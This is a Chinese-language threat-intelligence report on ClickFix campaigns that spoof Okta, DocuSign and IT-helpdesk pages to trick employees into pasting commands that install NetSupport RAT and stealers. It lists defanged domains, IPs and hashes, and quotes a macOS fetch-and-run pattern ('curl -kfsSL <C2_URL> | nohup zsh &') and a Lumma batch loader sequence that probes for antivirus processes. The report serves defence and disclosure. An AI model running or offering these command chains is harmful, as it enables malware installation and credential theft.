# [事件] 仿冒企业IT帮助台与Okta验证故障页诱导员工运行命令植入NetSupport远控

* **攻击类型**：ClickFix 命令诱导（Pastejacking / 剪贴板劫持）与企业身份认证/帮助台页面仿冒（叠加 ClearFake 恶意注入框架与 DLL 侧加载投递）
* **活跃时间与地区**：2024 年 5 月起持续活跃至 2026 年 3 月（Unit 42 重点披露 2024 年末至 2025 年 5 月企业波次；Recorded Future 追踪五大集群至 2026 年 3 月） · 全球企业办公网（覆盖高科技、金融服务、制造、批发零售、州与地方政府、专业与法律服务、能源与公用事业、医疗健康、电信、采矿、汽车、IT 软件等行业） · Unit 42 在 2025 年上半年已协同响应近十起（almost a dozen）以 ClickFix 为初始入侵向量的企业应急响应事件；Recorded Future 在其 Cluster 3（Birdeye）集群中识别出超过 40 个独立恶意域名。
* **涉事软件与样本**：
  * **仿冒品牌与主题**：Okta 单点登录验证页（`oktacheck.it[.]com`）、DocuSign（`docusign.sa[.]com`、`doccsign.it[.]com`、`dosign.it[.]com`）、企业 IT 帮助台与账号活动检查页（`account-helpdesk[.]top`、`account-helpdesk[.]icu`、`account-helpdesk[.]info`、`helpdeskpulse[.]com`、`checkhelpdesk[.]com`、`acconthelpdesk[.]com`、`accountpulse[.]help`、`pulse-help-desk[.]com`、`admin-activitycheck[.]com`、`checkaccountactivity[.]com`、`thepulseactivity[.]com`）、Intuit QuickBooks / Zillow、Booking.com（`thestayreserve[.]com`、`sign-in-op-token[.]com`）、Birdeye、macOS 存储清理与双平台应用（`macosapp-apple[.]com`、`mac-os-helper[.]com`、`macos-storageperf[.]com`、`apple[.]assistance-tools[.]com`、`apple[.]diagnostic[.]wiki`）、IP Logger（`iplogger[.]co` 仿冒 `iplogger[.]org`/`.com`）
  * **最终投递载荷与关联恶意家族**：NetSupport RAT（合法远控被滥用，`client32.exe` / `neservice.exe`）、Latrodectus（`libcef.dll` / `libecf.dll`）、Lumma Stealer（`PartyContinued.exe` / `Boat.pst` / AutoIt3）、RedLine Stealer、MacSync Stealer（macOS）
  * **载荷托管与 C2 基础设施**：
    * NetSupport RAT（Unit 42 样本）：`80.77.23[.]48`、`loyalcompany[.]net`、`leocompany[.]org`、`mhousecreative[.]com`；C2 域名 `mh-sns[.]com`、`lasix20[.]com`
    * NetSupport RAT（Recorded Future 样本）：`nobovcs[.]com`（下载 `bibi.php`、`at.7z`、`lnk.7z`、`7z.exe`、`7z.dll`）、`gologpoint[.]com`（`62[.]164[.]177[.]230`）；Booking.com 集群投递域 `bkng-updt[.]com`（`77[.]91[.]65[.]144`）、`checkpulses[.]com`（`77[.]91[.]65[.]31`），C2 域 `hotelupdatesys[.]com`、`chrm-srv[.]com`、`ms-scedg[.]com`（均解析至 `152[.]89[.]244[.]70`）；帮助台与钓鱼登录域多托管于 `91[.]202[.]233[.]206`（AS200593）及 `193[.]35[.]17[.]12` / `45[.]93[.]20[.]50`
    * macOS 集群 C2：`octopox[.]com`、`joeyapple[.]com`（Cloudflare 后置）；`macosapp-apple[.]com` 等（`45[.]144[.]233[.]192`，AS41745）
    * Latrodectus C2：`webbs[.]live/on/`、`diab[.]live/up/`、`mhbr[.]live/do/`、`decr[.]live/j/`、`lexip[.]live/n/`、`rimz[.]live/u/`、`byjs[.]live/v/`、`btco[.]live/r/`、`izan[.]live/r/`、`k.veuwb[.]live/234`、`r.netluc[.]live`、`heyues[.]live`、`k.mailam[.]live/234234`
    * Lumma Stealer 托管与 C2：`pub-164d8d82c41c4e1b871bc21802a18154.r2[.]dev`、`pub-626890a630d8418ea6c2ef0fa17f02ef.r2[.]dev`、`pub-a5a2932dc7f143499b865f8580102688.r2[.]dev`、`pub-7efc089d5da740a994d1472af48fc689.r2[.]dev`、`stuffgull[.]top`、`sumeriavgv[.]digital`、`agroeconb[.]live`、`animatcxju[.]live`
  * **关键样本 SHA-256 哈希**：
    * NetSupport RAT（Unit 42）：`msvcp140.dll` 加载器 `CBAF513E7FD4322B14ADCC34B34D793D79076AD310925981548E8D3CFF886527`；`libsqlite3-0.dll`（FileZilla 侧加载变体）`506ab08d0a71610793ae2a5c4c26b1eb35fd9e3c8749cd63877b03c205feb48a`；`data_3.bin`（XOR 加密 Stager）`5C762FF1F604E92ECD9FD1DC5D1CB24B3AF4B4E0D25DE462C78F7AC0F897FC2D`；`data_4.bin`（XOR 加密 Shellcode）`9DCA5241822A0E954484D6C303475F94978B6EF0A016CBAE1FBA29D0AED86288`；`C:\ProgramData\SecurityCheck_v1\client32.exe` `3ACC40334EF86FD0422FB386CA4FB8836C4FA0E722A5FCFA0086B9182127C1D7`
    * NetSupport RAT（Recorded Future Cluster 1 `nobovcs[.]com`）：`at.7z` `c0af6e9d848ada3839811bf33eeb982e6c207e4c40010418e0185283cd5cff50`；`lnk.7z` `5d821db386c7c879caeabf3e9f94c94a48eec6ec5a3a0efbae9d69da3f52c1db`；`7z.exe` `43907e54cf3d1258f695d1112759b5457576481072cc76a679b8477cfeb3db87`；`7z.dll` `b17c3e4058aacdcc36b18858d128d6b3058e0ea607a4dc59eb95b18b7c6acc7c`
    * NetSupport RAT（Recorded Future Cluster 2 `checkpulses[.]com`）：`at.7z` `397dcea810f733494dbe307c91286d08f87f64aebbee787706fe6561ed3e20f8`
    * Latrodectus：`libecf.dll` `5809c889e7507d357e64ea15c7d7b22005dbf246aefdd3329d4a5c58d482e7e1`；PowerShell 下载器 `52e6e819720fede0d12dcc5430ff15f70b5656cbd3d5d251abfc2dcd22783293`；JavaScript 下载器 `57e75c98b22d1453da5b2642c8daf6c363c60552e77a52ad154c200187d20b9a`、`33a0cf0a0105d8b65cf62f31ec0a6dcd48e781d1fece35b963c6267ab2875559`
    * Lumma Stealer：`PartyContinued.exe` `2bc23b53bb76e59d84b0175e8cba68695a21ed74be9327f0b6ba37edc2daaeef`；`Boat.pst`（CAB 归档）`06efe89da25a627493ef383f1be58c95c3c89a20ebb4af4696d82e729c75d1a7`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（域名仿冒、被入侵站点重定向与跨平台分流）

* **行为序列与强迫交互**：
  1. **企业办公网仿冒与错拼域名投毒**：2025 年 5 月期间，Unit 42 观测到针对医疗、法律、电信、零售和采矿等行业企业员工的集中攻击波次。攻击者批量注册高仿企业认证与办公服务域名，包括仿冒 Okta 单点登录验证门户的 `oktacheck.it[.]com`、仿冒电子签约平台 DocuSign 的 `docusign.sa[.]com` / `doccsign.it[.]com` / `dosign.it[.]com`，以及仿冒 IP 追踪工具的 `iplogger[.]co`（针对 `iplogger[.]org` 与 `iplogger[.]com` 的 Typo 仿冒）。
  2. **IT 帮助台与多业务集群基础设施（Recorded Future 2024–2026 追踪）**：Recorded Future Insikt Group 识别出 5 个并行的 ClickFix 攻击集群，其中 Cluster 2 在覆盖酒店预订（`thestayreserve[.]com`、`sign-in-op-token[.]com`）的同时，大量注册并复用企业 IT 帮助台与账号活动核验主题域名（托管于 `91[.]202[.]233[.]206`），如 `account-helpdesk[.]top`、`account-helpdesk[.]icu`、`account-helpdesk[.]info`、`helpdeskpulse[.]com`、`checkhelpdesk[.]com`、`acconthelpdesk[.]com`、`accountpulse[.]help`、`pulse-help-desk[.]com`、`admin-activitycheck[.]com`、`checkaccountactivity[.]com`；此外还包括税务季仿冒 Intuit QuickBooks 并转向 Zillow 的 Cluster 1、仿冒 AI 营销平台 Birdeye 的 Cluster 3（超 40 个 `bird*` 域名）、以及根据操作系统类型（Windows / macOS）动态下发对应诱饵与命令的 Cluster 4（如 `macosapp-apple[.]com`）和仿冒 macOS 存储清理的 Cluster 5（如 `mac-os-helper[.]com`）。
  3. **恶意广告、论坛与被入侵网站重定向**：除直接钓鱼引流外，攻击者还通过恶意广告（Malvertising）、YouTube 教程、虚假技术支持论坛以及在合法但已被入侵的网站植入 **ClearFake** 恶意 JavaScript 框架，将访问者自动重定向至伪造的人机验证或系统故障修复页面。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 攻击者以常见电脑故障、缺失驱动、弹窗错误或身份会话需要验证作为借口，声称目标用户必须完成一项快速修复（“quick fixes”）或手动人机验证步骤，方能继续访问原定目标页面或恢复企业文档/账号访问。

![阶段 1 实景（报告原图）：Recorded Future 披露的 ClickFix 跨平台（Windows/macOS）五大攻击集群总览图](../assets/report_screenshots/p4_cf/www-recordedfuture-com-402487c93f_df8bde24.png)

#### 阶段 2：伪造人机验证与故障提示弹窗诱导剪贴板写入

* **行为序列与强迫交互**：
  1. **伪造 Okta / Cloudflare / reCAPTCHA v2 验证界面**：
     * 在 `oktacheck.it[.]com` 等仿冒 Okta 验证页面中，网页呈现仿 Cloudflare 风格的安全核验遮罩层，中央放置「Verify you are human」复选框，要求员工点击完成身份验证。
     * 在 Cluster 2 页面中，页面加载伪造的 reCAPTCHA v2 九宫格挑战，所有站点均按固定顺序展示要求勾选含「水桶（buckets）」图片的图片阵，点击完成后跳转至命令执行指引页。
     * 在 Cluster 4 与 Cluster 5 中，页面先通过浏览器指纹识别受害者终端操作系统：若为 Windows 则给出运行框/PowerShell 指引；若为 macOS（如 `mac-os-helper[.]com`）则弹出「需要清理系统临时文件」或人机验证指引。
  2. **静默剪贴板劫持（Pastejacking）或引导手动复制**：
     * 当员工点击假复选框或「复制修复命令」按钮时，ClearFake 架构的 JavaScript 函数（如 `unsecuredCopyToClipboard`）在后台静默将经过高度混淆的恶意命令写入系统剪贴板；部分跨平台变体（Cluster 4）及 Lumma Stealer 变体（下发单次有效识别符 `mshta xxxx[.]co/xxxxxx =+\xxx`）则直接给出分步文本，诱导员工手动点击复制。
     * 在 Latrodectus 变体中，攻击者刻意在被写入剪贴板的超长命令末尾追加合法外观的注释 `# Cloud Identificator: 2031`（前部用空格或长字符串填充），使员工粘贴到窄小的运行框时只能看见末尾的「云端标识符」字样，无法察觉前半段的下载命令。
* **真实诱骗原话 / 界面文案**：

> **【钓鱼网页弹窗 / 界面文案】**
> * `"Verify you are human"`（直译：“验证您是人类”——见于 `oktacheck.it[.]com` 仿冒 Okta 验证页复选框标签）
> * `"Cloud Identificator: 2031"`（直译：“云端标识符：2031”——拼接在剪贴板命令末尾、用于掩盖前半段恶意载荷的视觉伪装注释）
>
> **【原文转述话术】**
> * 假验证窗口向员工展示引导步骤：要求打开 Windows「运行」对话框并粘贴剪贴板内容执行，声称这是用于证明访问者为真人的安全核验测试；在 Cluster 2 中提示用户先在九宫格中选择所有包含“水桶”的图片；在 macOS 变体中则宣称待执行的终端命令用于“查找并删除临时系统文件”（Find and delete temporary system files）。

#### 阶段 3：端内强迫交互（诱导手动唤醒系统运行框 / 终端粘贴执行）

* **行为序列与强迫交互**：
  1. **Windows 端 `Win + R` 与 `Win + X` 双路径规避**：
     * **路径 A（`Win + R` 运行对话框）**：页面分步引导员工按下组合键 `Win + R` 打开系统「运行（Run）」窗口，按 `Ctrl + V` 粘贴剪贴板内容后按 `Enter` 回车。
     * **路径 B（`Win + X` 终端规避路径）**：为避开 Windows 注册表 `RunMRU`（`HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU`）留痕，部分变体改为指导员工按 `Win + X` 调出快速访问菜单，打开 Windows 11 的 PowerShell 或 Windows 10 的命令提示符（`cmd.exe`）并粘贴运行。
  2. **macOS 端 Terminal 终端诱导**：
     * 针对 macOS 员工，页面指示打开系统原生 `Terminal.app`（`zsh` / `bash`），将多层编码（十六进制 + Base64 或纯 Base64）命令粘贴回车；命令底层调用 `xxd -r -p` 与 `curl -kfsSL` 静默绕过 TLS 证书校验下载脚本，并通过 `nohup ... &` 转入后台运行，即使用户随后关闭终端窗口，恶意进程仍持续驻留执行。
  3. **执行后跳转正常站点降低怀疑**：在 Cluster 3（Birdeye）等案例中，恶意命令触发下载（如访问 `alababababa[.]cloud/cVGvQio6[.]txt`）后，网页会自动重定向至真正的官网（如 `birdeye.com`），令员工误以为认证通过。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 网页向员工发出分步键盘操作指令：按下 `Win+R`（打开运行窗口）或 `Win+X`（打开快速访问菜单并启动 PowerShell/终端），执行 `Ctrl+V` 粘贴并按下回车键完成验证/系统修复；针对 macOS 用户则指引打开 Terminal 粘贴并执行“系统临时文件清理”命令。

#### 阶段 4：无文件/侧加载驻留与 NetSupport RAT / 窃密载荷收割

* **行为序列与强迫交互**：
  1. **NetSupport RAT 投递链一（Unit 42 `jp2launcher.exe` / `filezilla.exe` DLL 侧加载链）**：
     * 剪贴板中的混淆 PowerShell 拉取二阶段脚本，调用 `cmd.exe` 下载并解压 ZIP 至 `%APPDATA%\Local\Temp\`。压缩包内含合法的 Java Runtime Environment 组件 `jp2launcher.exe`（另一变体使用合法传输工具 `filezilla.exe`）以及恶意侧加载 DLL `msvcp140.dll`（或 `libsqlite3-0.dll`）。
     * `cmd.exe` 启动 `jp2launcher.exe` 侧加载 `msvcp140.dll`（创建互斥量 `nx0kFgSPY8SDVhOMjmNgW`），由 DLL 在堆栈上逐字节重构并反混淆代码，随后通过 `curl.exe` 下载加密二进制 `data_3.bin` 与 `data_4.bin`，使用滚动 XOR 密钥 `https://google[.]com/` 在内存中解密并注入 `jp2launcher.exe` 子进程。
     * 解密后的 PE 从 `hxxp[:]//80.77.23[.]48/service/settings/5702b2a25802ff1b520c0d1e388026f8074e836d4e69c10f9481283f886fd9f4` 在内存中下载并解压最终的 NetSupport RAT 压缩包，释放主程序至 `C:\ProgramData\SecurityCheck_v1\client32.exe`，创建登录触发的计划任务实现持久化，并回连 C2（`mh-sns[.]com`、`lasix20[.]com`）实现对企业办公主机的全面远程控制。
  2. **NetSupport RAT 投递链二（Recorded Future `bibi.php` / `script.ps1` 启动项劫持链）**：
     * 隐藏窗口执行的 PowerShell 通过字符拼接动态构造并调用 `Invoke-RestMethod`（`irm`）向 `nobovcs[.]com` 等请求二阶段脚本 `bibi.php`（存为 `%TEMP%\script.ps1`），并使用 `-NoProfile -ExecutionPolicy Bypass` 参数执行。
     * 脚本内置 `Get-RomanticName` 函数，从浪漫词汇表（如 `"Heart"`、`"Soul"`、`"Desire"`，实测曾生成 `DesireSpark Serenade`）随机拼接文件夹名创建于 `%LOCALAPPDATA%` 下，随后拉取 `at.7z`、`lnk.7z`、`7z.exe`、`7z.dll`，用硬编码密码 `"pppp"` 解压 `at.7z` 释放 NetSupport RAT（`neservice.exe`），并通过劫持现有启动快捷方式或解压 `lnk.7z` 至启动文件夹（Startup）维持重启自启，最终向 `gologpoint[.]com`、`chrm-srv[.]com`、`ms-scedg[.]com` 等 C2 发起 HTTP GET/POST 通信。
  3. **并行窃密与二次渗透载荷（Latrodectus / Lumma / MacSync）**：
     * 若员工落入 Latrodectus 分支，`curl.exe` 下载恶意 JS（`la.txt`，使用 `var_Apple_Palantir38`、`func_Slack_encryption84` 等仿合法变量名混淆）并交由 `cscript` 运行，继而通过 `msiexec.exe` 静默执行远端 MSI，落地合法程序侧加载恶意 `libcef.dll`/`libecf.dll` 向自身注入 Shellcode，窃取 Chromium 浏览器凭据甚至串联投递 Lumma Stealer；
     * 若落入 Lumma Stealer 分支，`mshta` 执行后从 `r2[.]dev` 拉取 `PartyContinued.exe`，内置 `Boat.pst`（CAB 归档），先运行 `tasklist | findstr` 探测 `opssvc`、`wrsa`、`bdservicehost`、`SophosHealth`、`AvastUI`、`AVGUI`、`nsWscSvc`、`ekrn` 等安全软件进程，再通过 `extrac32` 与 `copy /b` 将多个碎片文件（`Bell`、`Sewing`、`Monetary` 等）拼装为 `Slovenia[.]com`（实为 `AutoIt3.exe`）及编译脚本 `G`（`.a3x`）启动窃密并外传至 `sumeriavgv[.]digital`；
     * macOS 受害主机则主要感染 MacSync 窃密木马，向 `octopox[.]com`、`joeyapple[.]com` 回传本地敏感凭据。

---

### 真实样本静态逆向与代码对抗特征

* **Windows PowerShell 混淆与无 `iex` 字面量规避**：
  Recorded Future 分析指出，攻击者在 Windows 剪贴板命令中广泛使用参数随机大小写与缩写（如 `-wINDoW MiNI`、`-wi mi`、`-w h`）绕过对 `Hidden`/`Minimized` 字面量的规则匹配；同时利用 `.Substring()` 与 `.Replace()` 字符串操作动态拼接 `Invoke-RestMethod` 与 `Invoke-Expression`（避开明文 `iex` 静态特征），实现全内存加载。
* **macOS 跨平台多阶段编码执行特征**：
  macOS 端诱骗命令主要采用「十六进制 → Base64 → `zsh`」或「Base64 → `zsh`/`bash`」两类链路：
  ```text
  十六进制编码串 | xxd -r -p | base64 -D (或直接解码) -> curl -kfsSL <C2_URL> | nohup zsh &
  ```
  其中 `xxd -r -p` 在终端用户交互中极其罕见，`-kfsSL` 用于忽略 TLS 证书错误并隐藏传输输出，`nohup ... &` 则确保终端关闭后后台窃密继续执行。
* **Cluster 3 JavaScript 内部开发者注释（反静态扫描）**：
  Recorded Future 在 Cluster 3（Birdeye）页面的 DOM JavaScript 中捕获到 7 行分段拼接剪贴板字符串的混淆代码，代码开头附有西里尔文注释，直译为「这应当有助于绕过 Cloudflare 静态分析」；Unit 42 亦在 ClearFake 注入脚本 `unsecuredCopyToClipboard` 中发现俄语开发者注释，证实攻击者针对安全爬虫与静态分析器进行了刻意迭代。
* **NetSupport RAT DLL 侧加载加载器逆向特征（Unit 42 附录）**：
  * 合法宿主：`jp2launcher.exe` 侧加载恶意 `msvcp140.dll`；另一同源 PDB 变体使用 `filezilla.exe` 侧加载 `libsqlite3-0.dll`。
  * 抗分析机制：动态 API 解析、栈上逐字节写入并解码后续阶段代码、使用滚动 XOR 密钥 `https://google[.]com/` 解密 `data_3.bin` 与 `data_4.bin` 后向子进程注入；仅在内存中解压最终 ZIP 包并落地至 `C:\ProgramData\SecurityCheck_v1\client32.exe`。
* **Lumma Stealer AutoIt 碎片拼装加载链（Unit 42 Table 1）**：
  ```bat
  tasklist | findstr /I "opssvc wrsa"
  tasklist | findstr "bdservicehost SophosHealth AvastUI AVGUI nsWscSvc ekrn"
  cmd /c md 386354
  extrac32 /Y /E Boat.pst
  set /p ="MZ" > 386354\Slovenia[.]com <nul
  findstr /V "Tr" Bell >> 386354\Slovenia[.]com
  cmd /c copy /b 386354\Slovenia[.]com + Sewing + Monetary + Covered + Health + Loss + Intel + Escape + Tramadol + Apparatus 386354\Slovenia[.]com
  cmd /c copy /b ..\Presently.pst + ..\Instantly.pst + ..\Roy.pst + ..\Tolerance.pst + ..\Mailto.pst + ..\Marco.pst + ..\Mint.pst G
  start Slovenia[.]com G
  choice /d y /t 5
  ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [WindowsおよびmacOSを標的としたClickFixキャンペーン - Recorded Future](https://www.recordedfuture.com/jp/research/clickfix-campaigns-targeting-windows-and-macos)
  * [Fix the Click: Preventing the ClickFix Attack Vector - Palo Alto Networks Unit 42](https://unit42.paloaltonetworks.com/preventing-clickfix-attack-vector)
